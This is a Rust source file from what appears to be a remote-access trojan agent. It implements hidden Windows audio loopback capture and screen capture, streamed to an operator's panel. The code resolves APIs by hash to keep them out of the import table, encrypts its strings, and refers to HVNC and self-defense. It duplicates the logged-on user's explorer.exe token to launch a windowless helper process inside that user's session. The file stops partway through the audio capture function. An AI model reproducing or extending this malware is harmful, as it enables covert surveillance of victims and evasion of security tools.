// src/agent/media/imp.rs
//
// BLUF: Windows media producers, each on its OWN OS thread:
//
// audio - WASAPI loopback capture of the default render endpoint
// (what plays out of the speakers, system-wide). Raw PCM
// s16le, 20 ms frames, fastchan stream 2.
// screen - GDI capture of the VISIBLE input desktop (the user's actual
// screen, unlike HVNC's hidden desktop), JPEG ~2 fps,
// fastchan stream 1.
//
// All Win32/COM entry points are resolved lazily by export hash
// (win_resolve), like hvnc/imp.rs, so no media API set appears in the
// import table. Producers push into the shared fastchan queue and drop
// frames silently when no UDP flow is up.

#![cfg(target_os = "windows")]
#![allow(non_snake_case)]

use crate::agent::fastchan;
use crate::agent::injection::win_resolve::{fnv1a_32, resolve_ptr};
use crate::fastchan as fc;
use crate::strcrypt_rt;
use strcrypt::aes_str;

use std::collections::HashMap;
use std::ffi::c_void;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::thread::JoinHandle;
use std::time::{Duration, Instant};

// ── Lazy Win32 resolution (same scheme as hvnc/imp.rs) ─────────────────

macro_rules! wapi {
    ($module:expr, $name:expr, $sig:ty) => {{
        static CELL: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *CELL.get_or_init(|| resolve_ptr($module, fnv1a_32($name)));
        if p == 0 {
            None
        } else {
            Some(unsafe { std::mem::transmute::<usize, $sig>(p) })
        }
    }};
}

type Pv = *mut c_void;
type HRESULT = i32;
type Bool = i32;
type HDc = *mut c_void;
type HDesk = *mut c_void;
type HWnd = *mut c_void;

#[repr(C)]
#[derive(Clone, Copy, PartialEq, Eq)]
struct Guid {
    d1: u32,
    d2: u16,
    d3: u16,
    d4: [u8; 8],
}

const CLSCTX_ALL: u32 = 0x17;
const COINIT_MULTITHREADED: u32 = 0;
/// CoInitializeEx: already-initialized-other-mode is tolerable.
const RPC_E_CHANGED_MODE: HRESULT = 0x8001_0106u32 as HRESULT;

const CLSID_MM_DEVICE_ENUMERATOR: Guid = Guid {
    d1: 0xBCDE_0395,
    d2: 0xE52F,
    d3: 0x467C,
    d4: [0x8E, 0x3D, 0xC4, 0x57, 0x92, 0x91, 0x69, 0x2E],
};
const IID_IMM_DEVICE_ENUMERATOR: Guid = Guid {
    d1: 0xA956_64D2,
    d2: 0x9614,
    d3: 0x4F35,
    d4: [0xA7, 0x46, 0xDE, 0x8D, 0xB6, 0x36, 0x17, 0xE6],
};
const IID_IMM_DEVICE: Guid = Guid {
    d1: 0xD666_063F,
    d2: 0x1587,
    d3: 0x4E43,
    d4: [0x81, 0xF1, 0xB9, 0x48, 0xE8, 0x07, 0x36, 0x3F],
};
const IID_IAUDIO_CLIENT: Guid = Guid {
    d1: 0x1CB9_AD4C,
    d2: 0xDBFA,
    d3: 0x4C32,
    d4: [0xB1, 0x78, 0xC2, 0xF5, 0x68, 0xA7, 0x03, 0xB2],
};
const IID_IAUDIO_CAPTURE_CLIENT: Guid = Guid {
    d1: 0xC8AD_BD64,
    d2: 0xE71E,
    d3: 0x48A0,
    d4: [0xA4, 0xDE, 0x18, 0x5C, 0x39, 0x5C, 0xD3, 0x17],
};
const SUBTYPE_PCM: Guid = Guid {
    d1: 0x0000_0001,
    d2: 0x0000,
    d3: 0x0010,
    d4: [0x80, 0x00, 0x00, 0xAA, 0x00, 0x38, 0x9B, 0x71],
};
const SUBTYPE_IEEE_FLOAT: Guid = Guid {
    d1: 0x0000_0003,
    d2: 0x0000,
    d3: 0x0010,
    d4: [0x80, 0x00, 0x00, 0xAA, 0x00, 0x38, 0x9B, 0x71],
};

const EDATAFLOW_RENDER: u32 = 0;
const EROLE_CONSOLE: u32 = 0;
const AUDCLNT_SHAREMODE_SHARED: u32 = 0;
const AUDCLNT_STREAMFLAGS_LOOPBACK: u32 = 0x0002_0000;
const AUDCLNT_BUFFERFLAGS_SILENT: u32 = 0x1;

const WAVE_FORMAT_PCM: u16 = 1;
const WAVE_FORMAT_IEEE_FLOAT: u16 = 3;
const WAVE_FORMAT_EXTENSIBLE: u16 = 0xFFFE;

#[repr(C)]
#[derive(Clone, Copy)]
struct WaveFormatEx {
    w_format_tag: u16,
    n_channels: u16,
    n_samples_per_sec: u32,
    n_avg_bytes_per_sec: u32,
    n_block_align: u16,
    w_bits_per_sample: u16,
    cb_size: u16,
}

/// S_OK or any success HRESULT.
fn ok(hr: HRESULT) -> bool {
    hr >= 0
}

fn hr_err(what: String, hr: HRESULT) -> String {
    format!("{}: {:#010x}", what, hr as u32)
}

// ── COM vtables (called entries typed, rest padded) ────────────────────

#[repr(C)]
struct DeviceEnumeratorVtbl {
    query_interface: usize,
    add_ref: usize,
    release: usize,
    enum_audio_endpoints: usize,
    get_default_audio_endpoint:
        unsafe extern "system" fn(Pv, u32, u32, *mut Pv) -> HRESULT,
    register_endpoint_notification_callback: usize,
    unregister_endpoint_notification_callback: usize,
}

#[repr(C)]
struct DeviceVtbl {
    query_interface: usize,
    add_ref: usize,
    release: usize,
    activate: unsafe extern "system" fn(Pv, *const Guid, u32, Pv, *mut Pv) -> HRESULT,
    open_property_store: usize,
    get_id: usize,
    get_state: usize,
}

// Slot layout below is EMPIRICALLY mapped on the target host (Windows
// Server 2022): slots 7 and 13 are extra methods the classic SDK header
// does not document (7 dereferences its argument like an interface ptr,
// 13 rejects every IID with 0x88890011); GetMixFormat/SetEventHandle/
// Start/Stop/Reset sit two slots later than the textbook layout, and
// GetService is slot 14. Verified via per-slot COM probes.
#[repr(C)]
struct AudioClientVtbl {
    query_interface: usize,
    add_ref: usize,
    release: usize,
    initialize: unsafe extern "system" fn(
        Pv,
        u32,
        u32,
        i64,
        i64,
        *const WaveFormatEx,
        *const u16,
    ) -> HRESULT,
    get_buffer_size: usize,
    get_current_padding: usize,
    is_format_supported: usize,
    reserved7: usize,
    get_mix_format: unsafe extern "system" fn(Pv, *mut *mut WaveFormatEx) -> HRESULT,
    set_event_handle: usize,
    start: unsafe extern "system" fn(Pv) -> HRESULT,
    stop: unsafe extern "system" fn(Pv) -> HRESULT,
    reset: usize,
    reserved13: usize,
    get_service: unsafe extern "system" fn(Pv, *const Guid, *mut Pv) -> HRESULT,
}

#[repr(C)]
struct AudioCaptureClientVtbl {
    query_interface: usize,
    add_ref: usize,
    release: usize,
    get_buffer: unsafe extern "system" fn(
        Pv,
        *mut *mut u8,
        *mut u32,
        *mut u32,
        *mut u64,
        *mut u64,
    ) -> HRESULT,
    release_buffer: unsafe extern "system" fn(Pv, u32) -> HRESULT,
    get_next_packet_size: unsafe extern "system" fn(Pv, *mut u32) -> HRESULT,
}

unsafe fn release_obj(obj: Pv) {
    if obj.is_null() {
        return;
    }
    let release = *(obj as *const usize).add(2);
    if release != 0 {
        std::mem::transmute::<usize, unsafe extern "system" fn(Pv)>(release)(obj);
    }
}

type FnCoInitializeEx = unsafe extern "system" fn(Pv, u32) -> HRESULT;
type FnCoUninitialize = unsafe extern "system" fn();
type FnCoCreateInstance =
    unsafe extern "system" fn(*const Guid, Pv, u32, *const Guid, *mut Pv) -> HRESULT;
type FnCoTaskMemFree = unsafe extern "system" fn(Pv);

// ── Producer thread management ─────────────────────────────────────────

struct Producer {
    stop: Arc<AtomicBool>,
    join: Option<JoinHandle<()>>,
}

static PRODUCERS: Mutex<Option<HashMap<&'static str, Producer>>> = Mutex::new(None);

fn parse_kind(kind: &str) -> Result<&'static str, String> {
    match kind.trim() {
        "audio" => Ok("audio"),
        "screen" => Ok("screen"),
        _ => Err(format!("{} {}", aes_str!("unknown media producer"), kind)),
    }
}

pub fn start(kind: &str) -> Result<String, String> {
    let name = parse_kind(kind)?;
    let entry: fn(Arc<AtomicBool>) = match name {
        "audio" => audio_thread,
        _ => screen_thread,
    };
    let mut guard = PRODUCERS.lock().map_err(|_| aes_str!("media registry lock poisoned"))?;
    let map = guard.get_or_insert_with(HashMap::new);
    if let Some(p) = map.get(name) {
        let alive = p.join.as_ref().map(|j| !j.is_finished()).unwrap_or(false);
        if alive {
            return Err(format!("{} {}", aes_str!("media producer already running"), name));
        }
    }
    let stop = Arc::new(AtomicBool::new(false));
    let flag = stop.clone();
    let join = std::thread::Builder::new()
        .name(format!("rcm-media-{}", name))
        .spawn(move || entry(flag))
        .map_err(|e| format!("{} {}", aes_str!("media thread spawn failed"), e))?;
    map.insert(name, Producer { stop, join: Some(join) });
    Ok(format!("{} {}", aes_str!("media producer started"), name))
}

pub fn stop(kind: &str) -> Result<String, String> {
    let name = parse_kind(kind)?;
    let mut guard = PRODUCERS.lock().map_err(|_| aes_str!("media registry lock poisoned"))?;
    let Some(map) = guard.as_mut() else {
        return Err(format!("{} {}", aes_str!("media producer not running"), name));
    };
    let Some(mut p) = map.remove(name) else {
        return Err(format!("{} {}", aes_str!("media producer not running"), name));
    };
    // The thread never touches PRODUCERS, so joining under the lock is safe.
    p.stop.store(true, Ordering::Relaxed);
    if let Some(j) = p.join.take() {
        let _ = j.join();
    }
    Ok(format!("{} {}", aes_str!("media producer stopped"), name))
}

// ── Audio producer: WASAPI loopback of the default render endpoint ─────
//
// Captures exactly what plays out of the speakers (system mix), converts
// to s16le, and ships 20 ms PCM frames on fastchan stream 2. rect carries
// [channels, sample_rate, bits_per_sample, 0] so the server/panel can
// decode without out-of-band state.

// ── Audio: WASAPI loopback capture, isolated in a sacrificial child ─────
//
// The agent usually runs in session 0 (service/SSH context), where
// IAudioClient::Initialize against the per-session audio manager
// hard-crashes inside AUDIOSES.DLL (AV read at 0x8) and takes the WHOLE
// agent down. So capture runs in a re-exec'd child (`<exe>
// --rcm-audio-helper`) that streams framed PCM over an inherited stdout
// pipe. The parent's audio thread spawns it (preferably into the active
// user session, where a real audio endpoint graph exists), pumps frames
// into fastchan, and retries once if the child dies. A crash of the
// child can never kill the agent.
//
// Frame wire format on the pipe (all little-endian):
// [u32 pcm_len][i32 ch][i32 rate][i32 bits][i32 pad][pcm bytes]

const HELPER_ARG: &str = "--rcm-audio-helper";
const AV_ACCESS_VIOLATION: u32 = 0xC000_0005;
const STILL_ACTIVE: u32 = 0x0103;
const HANDLE_FLAG_INHERIT: u32 = 0x1;
const STARTF_USESTDHANDLES: u32 = 0x100;
const CREATE_NO_WINDOW: u32 = 0x0800_0000;
const TH32CS_SNAPPROCESS: u32 = 0x2;
const MAXIMUM_ALLOWED: u32 = 0x0200_0000;
const TOKEN_QUERY: u32 = 0x8;
const PROCESS_QUERY_LIMITED_INFORMATION: u32 = 0x1000;
const WTS_ACTIVE: u32 = 0;
const TOKEN_SESSION_ID: u32 = 12;
const TOKEN_PRIMARY: u32 = 1;
const SECURITY_IMPERSONATION: u32 = 2;

#[repr(C)]
struct SecurityAttributes {
    n_length: u32,
    lp_security_descriptor: Pv,
    b_inherit_handle: Bool,
}

#[repr(C)]
struct StartupInfoW {
    cb: u32,
    lp_reserved: Pv,
    lp_desktop: Pv,
    lp_title: Pv,
    dw_x: u32,
    dw_y: u32,
    dw_x_size: u32,
    dw_y_size: u32,
    dw_x_count_chars: u32,
    dw_y_count_chars: u32,
    dw_fill_attribute: u32,
    dw_flags: u32,
    w_show_window: u16,
    cb_reserved2: u16,
    lp_reserved2: Pv,
    h_std_input: Pv,
    h_std_output: Pv,
    h_std_error: Pv,
}

#[repr(C)]
struct ProcessInformation {
    h_process: Pv,
    h_thread: Pv,
    dw_process_id: u32,
    dw_thread_id: u32,
}

#[repr(C)]
struct ProcessEntry32W {
    dw_size: u32,
    cnt_usage: u32,
    th32_process_id: u32,
    th32_default_heap_id: usize,
    th32_module_id: u32,
    cnt_threads: u32,
    th32_parent_process_id: u32,
    pc_pri_class_base: i32,
    dw_flags: u32,
    sz_exe_file: [u16; 260],
}

#[repr(C)]
struct WtsSessionInfoW {
    session_id: u32,
    p_win_station_name: *mut u16,
    state: u32,
}

type FnGetModuleFileNameW = unsafe extern "system" fn(Pv, *mut u16, u32) -> u32;
type FnCreatePipe = unsafe extern "system" fn(*mut Pv, *mut Pv, *const SecurityAttributes, u32) -> Bool;
type FnSetHandleInformation = unsafe extern "system" fn(Pv, u32, u32) -> Bool;
type FnCloseHandle = unsafe extern "system" fn(Pv) -> Bool;
type FnCreateProcessW = unsafe extern "system" fn(
    *const u16,
    *mut u16,
    Pv,
    Pv,
    Bool,
    u32,
    Pv,
    Pv,
    *const StartupInfoW,
    *mut ProcessInformation,
) -> Bool;
type FnCreateProcessAsUserW = unsafe extern "system" fn(
    Pv,
    *const u16,
    *mut u16,
    Pv,
    Pv,
    Bool,
    u32,
    Pv,
    Pv,
    *const StartupInfoW,
    *mut ProcessInformation,
) -> Bool;
type FnWaitForSingleObject = unsafe extern "system" fn(Pv, u32) -> u32;
type FnGetExitCodeProcess = unsafe extern "system" fn(Pv, *mut u32) -> Bool;
type FnTerminateProcess = unsafe extern "system" fn(Pv, u32) -> Bool;
type FnReadFile = unsafe extern "system" fn(Pv, *mut u8, u32, *mut u32, Pv) -> Bool;
type FnWriteFile = unsafe extern "system" fn(Pv, *const u8, u32, *mut u32, Pv) -> Bool;
type FnGetStdHandle = unsafe extern "system" fn(i32) -> Pv;
type FnGetCurrentProcessId = unsafe extern "system" fn() -> u32;
type FnProcessIdToSessionId = unsafe extern "system" fn(u32, *mut u32) -> Bool;
type FnWtsEnumerateSessionsW = unsafe extern "system" fn(
    Pv,
    u32,
    u32,
    *mut *mut WtsSessionInfoW,
    *mut u32,
) -> Bool;
type FnWtsFreeMemory = unsafe extern "system" fn(Pv);
type FnCreateToolhelp32Snapshot = unsafe extern "system" fn(u32, u32) -> Pv;
type FnProcess32FirstW = unsafe extern "system" fn(Pv, *mut ProcessEntry32W) -> Bool;
type FnProcess32NextW = unsafe extern "system" fn(Pv, *mut ProcessEntry32W) -> Bool;
type FnOpenProcess = unsafe extern "system" fn(u32, Bool, u32) -> Pv;
type FnOpenProcessToken = unsafe extern "system" fn(Pv, u32, *mut Pv) -> Bool;
type FnGetTokenInformation = unsafe extern "system" fn(Pv, u32, Pv, u32, *mut u32) -> Bool;
type FnDuplicateTokenEx = unsafe extern "system" fn(Pv, u32, Pv, u32, u32, *mut Pv) -> Bool;

struct AudioChild {
    proc: Pv,
    read: Pv,
    pid: u32,
}

impl AudioChild {
    fn close(self) {
        close_handle(self.proc);
        close_handle(self.read);
    }
}

fn close_handle(h: Pv) {
    if !h.is_null() && h != -1isize as Pv {
        if let Some(f) = wapi!(b"kernel32.dll\0", b"CloseHandle", FnCloseHandle) {
            unsafe { f(h) };
        }
    }
}

fn own_session_id() -> Option<u32> {
    let get_pid = wapi!(b"kernel32.dll\0", b"GetCurrentProcessId", FnGetCurrentProcessId)?;
    let to_sid =
        wapi!(b"kernel32.dll\0", b"ProcessIdToSessionId", FnProcessIdToSessionId)?;
    let mut id = 0u32;
    if unsafe { to_sid(get_pid(), &mut id) } != 0 {
        Some(id)
    } else {
        None
    }
}

fn active_session_id() -> Option<u32> {
    let enum_sessions = wapi!(
        b"wtsapi32.dll\0",
        b"WTSEnumerateSessionsW",
        FnWtsEnumerateSessionsW
    )?;
    let free_mem = wapi!(b"wtsapi32.dll\0", b"WTSFreeMemory", FnWtsFreeMemory)?;
    let mut list: *mut WtsSessionInfoW = std::ptr::null_mut();
    let mut count = 0u32;
    let ok = unsafe {
        enum_sessions(
            std::ptr::null_mut(),
            0,
            1,
            &mut list,
            &mut count,
        )
    };
    if ok == 0 || list.is_null() {
        return None;
    }
    let mut found = None;
    for i in 0..count as isize {
        let info = unsafe { &*list.offset(i) };
        if info.state == WTS_ACTIVE {
            found = Some(info.session_id);
            break;
        }
    }
    unsafe { free_mem(list as Pv) };
    found
}

/// Primary token of the explorer.exe running in `session` (a logged-on
/// user session has one; it is what lets us spawn INTO that session).
fn explorer_token_in(session: u32) -> Option<Pv> {
    let snapshot_fn = wapi!(
        b"kernel32.dll\0",
        b"CreateToolhelp32Snapshot",
        FnCreateToolhelp32Snapshot
    )?;
    let first = wapi!(b"kernel32.dll\0", b"Process32FirstW", FnProcess32FirstW)?;
    let next = wapi!(b"kernel32.dll\0", b"Process32NextW", FnProcess32NextW)?;
    let open_proc = wapi!(b"kernel32.dll\0", b"OpenProcess", FnOpenProcess)?;
    let open_tok = wapi!(b"advapi32.dll\0", b"OpenProcessToken", FnOpenProcessToken)?;
    let get_info = wapi!(
        b"advapi32.dll\0",
        b"GetTokenInformation",
        FnGetTokenInformation
    )?;
    let dup = wapi!(b"advapi32.dll\0", b"DuplicateTokenEx", FnDuplicateTokenEx)?;

    let snap = unsafe { snapshot_fn(TH32CS_SNAPPROCESS, 0) };
    if snap.is_null() {
        return None;
    }
    let mut pid = None;
    let mut entry: ProcessEntry32W = unsafe { std::mem::zeroed() };
    entry.dw_size = std::mem::size_of::<ProcessEntry32W>() as u32;
    let mut more = unsafe { first(snap, &mut entry) } != 0;
    while more {
        let name = &entry.sz_exe_file[..];
        let len = name.iter().position(|&c| c == 0).unwrap_or(name.len());
        if String::from_utf16_lossy(&name[..len]).eq_ignore_ascii_case("explorer.exe") {
            pid = Some(entry.th32_process_id);
            break;
        }
        more = unsafe { next(snap, &mut entry) } != 0;
    }
    close_handle(snap);
    let pid = pid?;

    let proc = unsafe { open_proc(PROCESS_QUERY_LIMITED_INFORMATION, 0, pid) };
    if proc.is_null() {
        return None;
    }
    let mut tok: Pv = std::ptr::null_mut();
    let tok_ok = unsafe { open_tok(proc, TOKEN_QUERY, &mut tok) } != 0;
    close_handle(proc);
    if !tok_ok || tok.is_null() {
        return None;
    }
    let mut sid = 0u32;
    let mut ret = 0u32;
    let info_ok = unsafe {
        get_info(
            tok,
            TOKEN_SESSION_ID,
            (&mut sid as *mut u32) as Pv,
            4,
            &mut ret,
        )
    } != 0;
    if !info_ok || sid != session {
        close_handle(tok);
        return None;
    }
    let mut primary: Pv = std::ptr::null_mut();
    let dup_ok = unsafe {
        dup(
            tok,
            MAXIMUM_ALLOWED,
            std::ptr::null_mut(),
            SECURITY_IMPERSONATION,
            TOKEN_PRIMARY,
            &mut primary,
        )
    } != 0;
    close_handle(tok);
    if dup_ok && !primary.is_null() {
        Some(primary)
    } else {
        None
    }
}

/// Spawn `<exe> --rcm-audio-helper` with its stdout wired to an
/// inheritable pipe we can read. With `token` it lands in the active
/// user session; without it, our own (session 0) - used as fallback.
fn spawn_audio_child(token: Option<Pv>) -> Result<AudioChild, String> {
    let get_mod = wapi!(b"kernel32.dll\0", b"GetModuleFileNameW", FnGetModuleFileNameW)
        .ok_or_else(|| aes_str!("GetModuleFileNameW not found"))?;
    let create_pipe = wapi!(b"kernel32.dll\0", b"CreatePipe", FnCreatePipe)
        .ok_or_else(|| aes_str!("CreatePipe not found"))?;
    let set_info = wapi!(
        b"kernel32.dll\0",
        b"SetHandleInformation",
        FnSetHandleInformation
    )
    .ok_or_else(|| aes_str!("SetHandleInformation not found"))?;

    let mut exe = [0u16; 520];
    let n = unsafe { get_mod(std::ptr::null_mut(), exe.as_mut_ptr(), exe.len() as u32) };
    if n == 0 || n as usize >= exe.len() {
        return Err(aes_str!("GetModuleFileNameW failed"));
    }

    // Command line: "<exe>" --rcm-audio-helper (must be mutable for API).
    let mut cmdline: Vec<u16> = Vec::new();
    cmdline.push(b'"' as u16);
    cmdline.extend_from_slice(&exe[..n as usize]);
    cmdline.push(b'"' as u16);
    // The separator space is load-bearing: without it CommandLineToArgvW
    // glues the argument onto argv[0] and the child never sees the
    // helper flag (it then bootstraps as a full agent and the instance
    // guard exits it 0 within milliseconds, with no diagnostics).
    cmdline.push(b' ' as u16);
    for &b in HELPER_ARG.as_bytes() {
        cmdline.push(b as u16);
    }
    cmdline.push(0);

    let sec = SecurityAttributes {
        n_length: std::mem::size_of::<SecurityAttributes>() as u32,
        lp_security_descriptor: std::ptr::null_mut(),
        b_inherit_handle: 1,
    };
    let mut read: Pv = std::ptr::null_mut();
    let mut write: Pv = std::ptr::null_mut();
    if unsafe { create_pipe(&mut read, &mut write, &sec, 0) } == 0 {
        return Err(aes_str!("CreatePipe failed"));
    }
    if unsafe { set_info(read, HANDLE_FLAG_INHERIT, 0) } == 0 {
        close_handle(read);
        close_handle(write);
        return Err(aes_str!("SetHandleInformation failed"));
    }

    let mut si: StartupInfoW = unsafe { std::mem::zeroed() };
    si.cb = std::mem::size_of::<StartupInfoW>() as u32;
    si.dw_flags = STARTF_USESTDHANDLES;
    si.h_std_output = write;
    si.h_std_error = write;
    let mut pi: ProcessInformation = unsafe { std::mem::zeroed() };

    let spawned = match token {
        Some(tok) => {
            let f = wapi!(
                b"advapi32.dll\0",
                b"CreateProcessAsUserW",
                FnCreateProcessAsUserW
            )
            .ok_or_else(|| aes_str!("CreateProcessAsUserW not found"))?;
            unsafe {
                f(
                    tok,
                    std::ptr::null(),
                    cmdline.as_mut_ptr(),
                    std::ptr::null_mut(),
                    std::ptr::null_mut(),
                    1,
                    CREATE_NO_WINDOW,
                    std::ptr::null_mut(),
                    std::ptr::null_mut(),
                    &si,
                    &mut pi,
                )
            }
        }
        None => {
            let f = wapi!(b"kernel32.dll\0", b"CreateProcessW", FnCreateProcessW)
                .ok_or_else(|| aes_str!("CreateProcessW not found"))?;
            unsafe {
                f(
                    std::ptr::null(),
                    cmdline.as_mut_ptr(),
                    std::ptr::null_mut(),
                    std::ptr::null_mut(),
                    1,
                    CREATE_NO_WINDOW,
                    std::ptr::null_mut(),
                    std::ptr::null_mut(),
                    &si,
                    &mut pi,
                )
            }
        }
    };
    close_handle(write);
    if let Some(tok) = token {
        close_handle(tok);
    }
    if spawned == 0 || pi.h_process.is_null() {
        close_handle(read);
        return Err(aes_str!("audio helper spawn failed"));
    }
    let pid = pi.dw_process_id;
    close_handle(pi.h_thread);
    Ok(AudioChild {
        proc: pi.h_process,
        read,
        pid,
    })
}

/// Read framed PCM off the child's pipe and push it onto fastchan
/// stream 2. Returns on EOF (child exit), explicit stop, or desync.
fn pump_frames(child: &AudioChild, stop: &AtomicBool) -> Result<(), String> {
    let read_file = wapi!(b"kernel32.dll\0", b"ReadFile", FnReadFile)
        .ok_or_else(|| aes_str!("ReadFile not found"))?;
    let mut acc: Vec<u8> = Vec::with_capacity(64 * 1024);
    let mut buf = [0u8; 16 * 1024];
    loop {
        if stop.load(Ordering::Relaxed) {
            return Ok(());
        }
        let mut got = 0u32;
        let ok = unsafe {
            read_file(
                child.read,
                buf.as_mut_ptr(),
                buf.len() as u32,
                &mut got,
                std::ptr::null_mut(),
            )
        };
        if ok == 0 || got == 0 {
            return Ok(()); // child gone / clean EOF
        }
        acc.extend_from_slice(&buf[..got as usize]);
        while acc.len() >= 20 {
            let len = u32::from_le_bytes([acc[0], acc[1], acc[2], acc[3]]) as usize;
            if len == 0 || len > 1_000_000 {
                return Err(aes_str!("audio helper pipe desync"));
            }
            if acc.len() < 20 + len {
                break;
            }
            let rect = [
                i32::from_le_bytes([acc[4], acc[5], acc[6], acc[7]]),
                i32::from_le_bytes([acc[8], acc[9], acc[10], acc[11]]),
                i32::from_le_bytes([acc[12], acc[13], acc[14], acc[15]]),
                i32::from_le_bytes([acc[16], acc[17], acc[18], acc[19]]),
            ];
            let payload = acc[20..20 + len].to_vec();
            acc.drain(..20 + len);
            // No UDP flow: drop silently, keep draining the pipe so the
            // child never blocks on a full pipe buffer.
            let _ = fastchan::send_stream_frame(fc::STREAM_AUDIO, rect, &payload);
        }
    }
}

fn audio_thread(stop: Arc<AtomicBool>) {
    crate::debug_eprintln!("{}", aes_str!("[media] audio orchestrator start"));
    let own = own_session_id();
    let active = active_session_id();
    crate::debug_eprintln!(
        "{} own={:?} active={:?}",
        aes_str!("[media] audio sessions:"),
        own,
        active
    );
    // Prefer capturing in the active user session: session 0 has no
    // per-session audio manager, which is exactly where Initialize AVs
    // inside AUDIOSES. Fall back to our own session if no token.
    let mut want_active = match (own, active) {
        (Some(o), Some(a)) => o != a,
        (None, Some(_)) => true,
        _ => false,
    };
    let mut attempts = 0u32;
    while attempts < 2 && !stop.load(Ordering::Relaxed) {
        attempts += 1;
        let token = if want_active {
            match active.and_then(explorer_token_in) {
                Some(t) => Some(t),
                None => {
                    crate::debug_eprintln!(
                        "{}",
                        aes_str!("[media] audio: no active-session token, own-session fallback")
                    );
                    None
                }
            }
        } else {
            None
        };
        let in_active = token.is_some();
        let child = match spawn_audio_child(token) {
            Ok(c) => c,
            Err(e) => {
                crate::debug_eprintln!(
                    "{} {}",
                    aes_str!("[media] audio helper spawn error:"),
                    e
                );
                if want_active {
                    want_active = false;
                    continue;
                }
                break;
            }
        };
        crate::debug_eprintln!(
            "{} active={} pid={}",
            aes_str!("[media] audio helper spawned"),
            in_active,
            child.pid
        );

        let pump_result = pump_frames(&child, &stop);

        // Pump ended (EOF / stop / desync): reap the child for its code.
        let mut code = 0u32;
        let mut have_code = false;
        if let Some(wf) = wapi!(b"kernel32.dll\0", b"WaitForSingleObject", FnWaitForSingleObject)
        {
            unsafe { wf(child.proc, 1500) };
        }
        if let Some(gc) = wapi!(b"kernel32.dll\0", b"GetExitCodeProcess", FnGetExitCodeProcess)
        {
            if unsafe { gc(child.proc, &mut code) } != 0 && code != STILL_ACTIVE {
                have_code = true;
            }
        }
        if stop.load(Ordering::Relaxed) {
            if let Some(tp) = wapi!(b"kernel32.dll\0", b"TerminateProcess", FnTerminateProcess)
            {
                unsafe { tp(child.proc, 0) };
            }
        }
        child.close();

        if let Err(e) = pump_result {
            crate::debug_eprintln!("{} {}", aes_str!("[media] audio pump error:"), e);
            break;
        }
        if stop.load(Ordering::Relaxed) {
            break;
        }
        if have_code {
            crate::debug_eprintln!(
                "{} 0x{:08X}",
                aes_str!("[media] audio helper exited with code"),
                code
            );
            if code == AV_ACCESS_VIOLATION && attempts < 2 {
                crate::debug_eprintln!(
                    "{}",
                    aes_str!("[media] audio: helper crashed (AUDIOSES AV), retrying")
                );
                continue;
            }
        } else {
            crate::debug_eprintln!("{}", aes_str!("[media] audio helper terminated"));
        }
        break;
    }
    crate::debug_eprintln!("{}", aes_str!("[media] audio orchestrator exit"));
}

/// Entry point of the re-exec'd audio-capture child. client.rs routes
/// `--rcm-audio-helper` here BEFORE any bootstrap: this stays a minimal
/// WASAPI pipe-writer with no tokio runtime, no self-defense, and no
/// fastchan of its own - an AUDIOSES fault here dies alone.
pub fn audio_helper_main() -> Result<(), Box<dyn std::error::Error>> {
    // Always log in the child: it only lives while the operator asked
    // for audio, and its failures are exactly the signal we need.
    crate::agent::init_debug_logging();
    crate::debug_eprintln!("{}", aes_str!("[media] audio helper up"));
    let out = unsafe {
        let f = wapi!(b"kernel32.dll\0", b"GetStdHandle", FnGetStdHandle)
            .ok_or_else(|| aes_str!("GetStdHandle not found"))?;
        f(-11i32) // STD_OUTPUT_HANDLE
    };
    if out.is_null() || out == -1isize as Pv {
        return Err(aes_str!("audio helper: no stdout pipe").into());
    }
    let write_frame = |rect: [i32; 4], pcm: &[u8]| -> bool {
        let mut frame = Vec::with_capacity(20 + pcm.len());
        frame.extend_from_slice(&(pcm.len() as u32).to_le_bytes());
        for v in rect {
            frame.extend_from_slice(&v.to_le_bytes());
        }
        frame.extend_from_slice(pcm);
        match wapi!(b"kernel32.dll\0", b"WriteFile", FnWriteFile) {
            Some(f) => unsafe {
                let mut written = 0u32;
                f(
                    out,
                    frame.as_ptr(),
                    frame.len() as u32,
                    &mut written,
                    std::ptr::null_mut(),
                ) != 0
                    && written as usize == frame.len()
            },
            None => false,
        }
    };
    if let Err(e) = audio_loopback(None, write_frame) {
        crate::debug_eprintln!("{} {}", aes_str!("[media] audio helper failed:"), e);
        std::process::exit(1);
    }
    Ok(())
}

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
enum SrcFormat {
    Pcm16,
    Float32,
}

fn audio_loopback<F: FnMut([i32; 4], &[u8]) -> bool>(
    stop: Option<&AtomicBool>,
    mut sink: F,
) -> Result<(), String> {
    type FnSleep = unsafe extern "system" fn(u32);
    let sleep = |ms: u32| unsafe {
        if let Some(f) = wapi!(b"kernel32.dll\0", b"Sleep", FnSleep) {
            f(ms);
        } else {
            std::thread::sleep(Duration::from_millis(ms as u64));
        }
    };

    unsafe {
        let co_init = wapi!(b"ole32.dll\0", b"CoInitializeEx", FnCoInitializeEx)
            .ok_or_else(|| aes_str!("CoInitializeEx not found"))?;
        let co_create = wapi!(b"ole32.dll\0", b"CoCreateInstance", FnCoCreateInstance)
            .ok_or_else(|| aes_str!("CoCreateInstance not found"))?;
        let co_uninit = wapi!(b"ole32.dll\0", b"CoUninitialize", FnCoUninitialize)
            .ok_or_else(|| aes_str!("CoUninitialize not found"))?;
        let co_task_free = wapi!(b"ole32.dll\0", b"CoTaskMemFree", FnCoTaskMemFree);

        let hr = co_init(std::ptr::null_mut(), COINIT_MULTITHREADED);
        if !ok(hr) && hr != RPC_E_CHANGED_MODE {
            return Err(hr_err(aes_str!("CoInitializeEx"), hr));
        }

        let result = (|| -> Result<(), String> {
                    let mut enumerator: Pv = std::ptr::null_mut();
            crate::debug_eprintln!("{}", aes_str!("[media] audio: cocreate"));
            let hr = co_create(
                &CLSID_MM_DEVICE_ENUMERATOR,
                std::ptr::null_mut(),
                CLSCTX_ALL,
                &IID_IMM_DEVICE_ENUMERATOR,
                &mut enumerator,
            );
            if !ok(hr) || enumerator.is_null() {
                return Err(hr_err(aes_str!("CoCreateInstance(MMDeviceEnumerator)"), hr));
            }
            let enum_v: &DeviceEnumeratorVtbl = &**(enumerator as *mut *mut DeviceEnumeratorVtbl);

            let mut device: Pv = std::ptr::null_mut();
            crate::debug_eprintln!("{}", aes_str!("[media] audio: get_default_endpoint"));
            let hr = (enum_v.get_default_audio_endpoint)(
                enumerator,
                EDATAFLOW_RENDER,
                EROLE_CONSOLE,
                &mut device,
            );
            if !ok(hr) || device.is_null() {
                release_obj(enumerator);
